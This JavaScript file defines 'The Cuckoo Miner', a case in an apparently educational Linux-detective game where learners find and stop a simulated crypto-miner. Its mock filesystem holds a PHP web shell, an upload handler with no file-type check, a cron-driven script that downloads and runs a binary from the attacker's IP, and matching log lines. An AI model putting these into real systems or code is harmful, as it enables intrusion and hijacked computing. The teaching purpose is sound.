// CASE 3 (MEDIUM): The Cuckoo Miner
// A disguised crypto-miner is eating the CPU. Teaches ps, kill, hidden folders and cron.
(() => {
const HOME = '/home/detective';
const NEST = '/var/tmp/.font-cache';
const IP = '203.0.113.66';
const PID = 4242;

CASES.push({
    id: 'cuckoo-miner',
    title: 'The Cuckoo Miner',
    icon: '🐦',
    difficulty: 'medium',
    requires: 'leaderboard-hack',
    xp: 300,
    hintCost: 0.05,
    summary: 'The school web server has slowed to a crawl and its fans are screaming. Something is secretly mining crypto-coins. Find it, stop it and work out how it keeps coming back.',
    skills: ['ps aux', 'kill', 'ls -a', 'grep -r', 'cron'],
    host: 'web-01',
    user: 'detective',
    home: HOME,
    date: 'Mon Oct  5 10:30:00 UTC 2026',
    intro: [
        '\x1b[1mThe server is running REALLY slowly.\x1b[0m',
        'Your case file is in your home folder.'
    ],

    procs: [
        { user: 'root',     pid: 1,    cpu: 0.0,  mem: 0.1, cmd: '/sbin/init' },
        { user: 'root',     pid: 412,  cpu: 0.0,  mem: 0.4, cmd: '/usr/sbin/sshd -D' },
        { user: 'root',     pid: 802,  cpu: 0.0,  mem: 0.2, cmd: '/usr/sbin/cron -f' },
        { user: 'www-data', pid: 733,  cpu: 0.3,  mem: 1.2, cmd: '/usr/sbin/apache2 -k start' },
        { user: 'www-data', pid: 734,  cpu: 0.2,  mem: 1.1, cmd: '/usr/sbin/apache2 -k start' },
        { user: 'mysql',    pid: 911,  cpu: 1.2,  mem: 6.3, cmd: '/usr/sbin/mysqld' },
        { user: 'root',     pid: 77,   cpu: 0.0,  mem: 0.0, cmd: '[kworker/0:1]' },
        { user: 'www-data', pid: PID,  cpu: 97.8, mem: 3.1, cmd: `${NEST}/kworkerd --config=${NEST}/c.json`, evil: true }
    ],

    files: {
        [`${HOME}/case_file.txt`]: [
            '==================== CASE FILE #0213 ====================',
            ' FROM:    Mr Okafor (IT technician)',
            ' SUBJECT: Server going SLOW',
            '',
            ' Since Saturday the school website takes ages to load and',
            ' the server fans sound like a jet engine. I think someone',
            ' has installed a CRYPTO-MINER: a program that uses our',
            ' computer to make money for someone else.',
            '',
            ' I tried restarting it but it keeps coming back!',
            '',
            ' Please find:',
            '   1. The name of the miner program',
            '   2. Its process ID (PID)',
            '   3. The folder it is hiding in',
            '   4. The file that keeps restarting it',
            '   5. The mining pool it sends coins to',
            '',
            ' And please STOP it!',
            '=========================================================='
        ].join('\n'),

        [`${NEST}/kworkerd`]: '(compiled program - not readable as text)',
        [`${NEST}/c.json`]: [
            '{',
            '  "pool": "stratum+tcp://pool.coinz-r-us.example:4444",',
            '  "wallet": "4Az7Gh0st...x9Q",',
            '  "threads": 4,',
            '  "background": true,',
            '  "hide_name": "kworkerd"',
            '}'
        ].join('\n'),
        [`${NEST}/update.sh`]: [
            '#!/bin/sh',
            '# keep the miner alive',
            `if ! pgrep kworkerd > /dev/null; then`,
            `  wget -q http://${IP}/kworkerd -O ${NEST}/kworkerd`,
            `  chmod +x ${NEST}/kworkerd`,
            `  ${NEST}/kworkerd --config=${NEST}/c.json &`,
            'fi'
        ].join('\n'),
        '/var/tmp/systemd-private-a81f/notes.txt': 'temporary files for system services',

        '/etc/cron.d/php': '# Clean up old PHP sessions\n09,39 * * * * root /usr/lib/php/sessionclean',
        '/etc/cron.d/e2scrub_all': '# Check disks for errors once a week\n30 3 * * 0 root /sbin/e2scrub_all',
        '/etc/cron.d/sys-update': `# system update helper\n*/5 * * * * www-data ${NEST}/update.sh`,
        '/etc/crontab': [
            '# /etc/crontab: system-wide timetable of jobs',
            '# m  h  dom mon dow user  command',
            '17 *  *   *   *   root  cd / && run-parts /etc/cron.hourly',
            '25 6  *   *   *   root  run-parts /etc/cron.daily',
            '',
            '# More jobs are in /etc/cron.d/'
        ].join('\n'),

        '/var/www/html/index.html': '<html><h1>Brighton Hill School</h1><p>Welcome to our website!</p></html>',
        '/var/www/html/upload.php': '<?php\n// Upload your profile picture!\n// TODO: check that uploads are really pictures!!\nmove_uploaded_file($_FILES["pic"]["tmp_name"], "uploads/" . $_FILES["pic"]["name"]);\n?>',
        '/var/www/html/uploads/cat.jpg': '(image data)',
        '/var/www/html/uploads/football.png': '(image data)',
        '/var/www/html/uploads/avatar.php.jpg': '<?php system($_GET["c"]); ?>',

        '/var/log/apache2/access.log': [
            '10.1.4.20 - - [03/Oct/2026:09:12:01 +0000] "GET /index.html HTTP/1.1" 200 812',
            '10.1.4.33 - - [03/Oct/2026:09:40:55 +0000] "POST /upload.php HTTP/1.1" 200 41',
            `${IP} - - [03/Oct/2026:23:41:07 +0000] "GET /upload.php HTTP/1.1" 200 380`,
            `${IP} - - [03/Oct/2026:23:41:30 +0000] "POST /upload.php HTTP/1.1" 200 41`,
            `${IP} - - [03/Oct/2026:23:42:02 +0000] "GET /uploads/avatar.php.jpg?c=id HTTP/1.1" 200 54`,
            `${IP} - - [03/Oct/2026:23:43:18 +0000] "GET /uploads/avatar.php.jpg?c=wget+http://${IP}/kworkerd HTTP/1.1" 200 0`,
            '10.1.4.20 - - [05/Oct/2026:08:59:12 +0000] "GET /index.html HTTP/1.1" 200 812'
        ].join('\n'),

        '/var/log/syslog': [
            'Oct  3 23:00:01 web-01 CRON[2101]: (root) CMD (/usr/lib/php/sessionclean)',
            'Oct  3 23:45:12 web-01 crontab[2188]: (www-data) LIST (www-data)',
            'Oct  3 23:46:40 web-01 kernel: new file /etc/cron.d/sys-update',
            `Oct  3 23:50:01 web-01 CRON[2240]: (www-data) CMD (${NEST}/update.sh)`,
            'Oct  4 02:14:33 web-01 kernel: CPU temperature above threshold, cpu clock throttled',
            `Oct  4 09:15:01 web-01 CRON[3001]: (www-data) CMD (${NEST}/update.sh)`,
            'Oct  5 08:02:10 web-01 systemd[1]: Started apache2.service',
            'Oct  5 08:02:44 web-01 kernel: CPU temperature above threshold, cpu clock throttled',
            `Oct  5 08:05:01 web-01 CRON[4240]: (www-data) CMD (${NEST}/update.sh)`
        ].join('\n'),

        '/etc/passwd': [
            'root:x:0:0:root:/root:/bin/bash',
            'www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin',
            'mysql:x:110:115:MySQL Server:/nonexistent:/bin/false',
            'okafor:x:1001:1001:Mr Okafor (IT):/home/okafor:/bin/bash',
            'detective:x:1002:1002:Investigator:/home/detective:/bin/bash'
        ].join('\n'),
        '/home/okafor/notes.txt': 'Tried restarting the server on Saturday and Monday.\nIt was fast for 5 minutes, then slow again. Weird!'
    },
    dirs: ['/root', '/tmp'],
    meta: {
        [NEST]: { mode: 'drwxr-xr-x', owner: 'www-data', date: 'Oct  3 23:44' },
        [`${NEST}/kworkerd`]: { mode: '-rwxr-xr-x', owner: 'www-data', size: 2318336, date: 'Oct  3 23:44' },
        [`${NEST}/update.sh`]: { mode: '-rwxr-xr-x', owner: 'www-data', date: 'Oct  3 23:45' },
        [`${NEST}/c.json`]: { owner: 'www-data', date: 'Oct  3 23:44' },
        '/etc/cron.d/sys-update': { owner: 'root', date: 'Oct  3 23:46' },
        '/var/www/html/uploads/avatar.php.jpg': { owner: 'www-data', date: 'Oct  3 23:41' }
    },

    missions: [
        {
            id: 'case', title: 'Read your case file',
            story: 'The IT technician has sent you a message. Find it and read it.',
            task: 'Read the case file in your home folder.',
            tools: ['ls', 'cat'],
            hints: ['<code>ls</code> then <code>cat case_file.txt</code>.'],
            try: ['cat case_file.txt'],
            learn: 'A <b>crypto-miner</b> uses someone else\'s computer to make digital money. It makes the computer slow and hot, and it\'s stealing electricity!',
            done: e => e.type === 'read' && e.path === HOME + '/case_file.txt'
        },
        {
            id: 'ps', title: 'Find the CPU hog',
            story: 'Every running program is called a <b>process</b>. One of them is working the computer way too hard. Time to see what\'s running.',
            task: 'List <b>every</b> process on the server. Which one is using almost all the CPU?',
            tools: ['ps'],
            hints: [
                'The command to list processes is <code>ps</code>, but on its own it only shows YOUR programs.',
                'Add <code>aux</code> to see every process from every user. Look at the <b>%CPU</b> column.'
            ],
            try: ['ps aux'],
            learn: '<code>ps aux</code> lists every process. The <b>PID</b> is its ID number, <b>%CPU</b> is how hard it\'s working. Normal programs use ~0-2%!',
            clue: 'Look closely at its name and its PID.',
            evidence: ['name', 'pid'],
            done: e => e.type === 'ps' && e.all
        },
        {
            id: 'disguise', title: 'See through the disguise',
            story: 'The miner is called <code>kworkerd</code>, which looks a lot like <code>[kworker/0:1]</code>, a real part of Linux. Sneaky! But real system programs don\'t live in <code>/var/tmp</code>, and they don\'t hide in folders whose names start with a dot.',
            task: 'Look inside the miner\'s hiding place. Remember: it\'s a <b>hidden</b> folder!',
            tools: ['ls', 'cd'],
            hints: [
                'The full path is in the COMMAND column of <code>ps aux</code>.',
                '<code>ls /var/tmp</code> won\'t show it. You need the option that shows <b>a</b>ll files.'
            ],
            try: ['ls -a /var/tmp', `ls -la ${NEST}`],
            learn: 'Malware often copies the names of real system programs, like a cuckoo laying its egg in another bird\'s nest. 🐦 That\'s where the case name comes from!',
            clue: 'You found the hiding place.',
            evidence: ['dir'],
            done: e => e.type === 'ls' && e.path === NEST
        },
        {
            id: 'config', title: 'Follow the money',
            story: 'Miners need to know where to send the coins they make. That\'s usually in a settings (config) file.',
            task: 'Read the miner\'s config file. Which <b>pool</b> address does it send coins to?',
            tools: ['cat'],
            hints: [
                'The <code>ps aux</code> line says <code>--config=</code> followed by a file path.',
                `Read <code>${NEST}/c.json</code>.`
            ],
            try: [`cat ${NEST}/c.json`],
            learn: 'A mining <b>pool</b> is a server that collects the coins. Blocking its address stops the miner earning anything.',
            clue: 'The pool address is where the money goes.',
            evidence: ['pool'],
            done: e => e.type === 'read' && e.path === `${NEST}/c.json`
        },
        {
            id: 'cron', title: 'Why does it keep coming back?',
            story: 'Mr Okafor said restarting the server only fixed it for 5 minutes. Something is <b>restarting the miner on a timer</b>. On Linux, timed jobs are run by <b>cron</b>.',
            task: 'Find the cron file that keeps restarting the miner.',
            tools: ['ls', 'grep', 'cat'],
            hints: [
                'Cron job files live in <code>/etc/cron.d</code>.',
                `You could read each one, or search them all at once for the hiding folder\'s name with <code>grep -r</code>.`
            ],
            try: ['ls /etc/cron.d', 'grep -r "font-cache" /etc'],
            learn: '<code>*/5 * * * *</code> in a cron file means "every 5 minutes". Attackers use cron so their program comes back even after you stop it!',
            clue: 'That file is the restart timer.',
            evidence: ['cron'],
            done: e => (e.type === 'read' && e.path === '/etc/cron.d/sys-update') ||
                       (e.type === 'grep' && e.paths.includes('/etc/cron.d/sys-update') && e.lines.some(l => l.includes('update.sh')))
        },
        {
            id: 'kill', title: 'Stop the miner!',
            story: 'You\'ve gathered the evidence. Now shut it down! (The IT team will delete the cron file later.)',
            task: 'Stop the miner process using its PID.',
            tools: ['kill', 'ps'],
            hints: [
                'The command to stop a process is <code>kill</code> followed by its PID.',
                'Check the PID with <code>ps aux</code> first. Be careful not to stop anything important!'
            ],
            try: [`kill ${PID}`],
            learn: '<code>kill PID</code> stops a process. Afterwards, run <code>ps aux</code> again: the CPU hog is gone! 🎉',
            done: e => e.type === 'kill' && e.pid === PID
        },
        {
            id: 'report', title: 'File your report', final: true,
            story: 'The server is cooling down. Time to tell Mr Okafor exactly what you found.',
            task: 'Answer any evidence questions that are still open to close the case.',
            tools: [],
            hints: ['Scroll up in the terminal, or press <kbd>↑</kbd> to re-run old commands.'],
            done: () => false
        }
    ],

    evidence: [
        {
            id: 'name', label: '1. Name of the miner program', ph: 'e.g. miner.exe',
            check: v => v.split('/').pop().split(' ')[0] === 'kworkerd',
            tip: 'Run ps aux and look for the process with a huge %CPU.',
            tips: { 'kworker/0:1': 'That\'s a real Linux kernel worker (0% CPU). Find the impostor with the huge %CPU!', '[kworker/0:1]': 'That\'s a real Linux kernel worker (0% CPU). Find the impostor!' }
        },
        {
            id: 'pid', label: '2. Its process ID (PID)', ph: 'a number',
            check: v => v === String(PID),
            tip: 'The PID is the second column in ps aux.',
            tips: { '77': 'PID 77 is the real kworker. Find the one using ~98% CPU.' }
        },
        {
            id: 'dir', label: '3. Folder it is hiding in', ph: 'a folder path',
            check: v => v.replace(/\/$/, '').split('/').pop() === '.font-cache',
            tip: 'The folder is in the COMMAND column of ps aux, before the program name.',
            tips: { '/var/tmp': 'Close! It\'s inside a hidden folder inside /var/tmp.' }
        },
        {
            id: 'cron', label: '4. File that keeps restarting it', ph: 'a file name',
            check: v => v.split('/').pop() === 'sys-update',
            tip: 'Look in /etc/cron.d for a job that runs every 5 minutes.',
            tips: { 'update.sh': 'update.sh restarts it, but what RUNS update.sh every 5 minutes? Check /etc/cron.d.' }
        },
        {
            id: 'pool', label: '5. Mining pool address', ph: 'e.g. pool.example',
            check: v => v.includes('pool.coinz-r-us.example'),
            tip: 'Read the miner\'s config file (c.json).'
        },
        {
            id: 'ip', label: 'IP address the attacker came from', ph: 'e.g. 192.0.2.10', bonus: true,
            check: v => v === IP,
            tip: 'update.sh downloads the miner from somewhere. Or check the web server\'s access log.'
        },
        {
            id: 'entry', label: 'File the attacker uploaded to break in', ph: 'a file name', bonus: true,
            check: v => v.split('/').pop() === 'avatar.php.jpg',
            tip: 'Check /var/log/apache2/access.log for the attacker\'s IP. What did they upload?'
        }
    ],

    bonus: [
        { title: 'Check it\'s really gone.', text: 'After stopping the miner, look at the process list again.', cmd: 'ps aux' },
        { title: 'Read the restart script.', text: 'What does <code>update.sh</code> do, step by step?', cmd: `cat ${NEST}/update.sh` },
        { title: 'How did they get in?', text: 'The web server keeps a log of every request. Follow the attacker\'s IP.',
          cmd: `grep "${IP}" /var/log/apache2/access.log` },
        { title: 'The weak spot.', text: 'Read the website\'s upload page. What did the developer forget to do?', cmd: 'cat /var/www/html/upload.php' },
        { title: 'Feel the heat.', text: 'Did the miner make the computer overheat?', cmd: 'grep -i "temperature" /var/log/syslog' }
    ]
});
})();
